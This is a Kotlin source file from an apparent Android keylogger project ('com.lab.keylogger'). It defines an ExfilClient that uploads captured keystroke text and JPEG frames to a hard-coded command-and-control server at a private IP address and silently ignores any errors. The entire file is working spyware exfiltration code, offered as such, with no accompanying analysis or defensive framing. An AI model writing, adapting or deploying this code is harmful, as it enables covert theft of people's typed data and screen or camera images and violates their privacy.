package com.lab.keylogger

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody

object ExfilClient {
    private val client = OkHttpClient()
    private const val C2_BASE = "http://192.168.1.3:8080"

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url("$C2_BASE/log").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun sendFrame(jpeg: ByteArray) {
        val body = jpeg.toRequestBody("image/jpeg".toMediaType())
        val req = Request.Builder().url("$C2_BASE/frame").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }
}
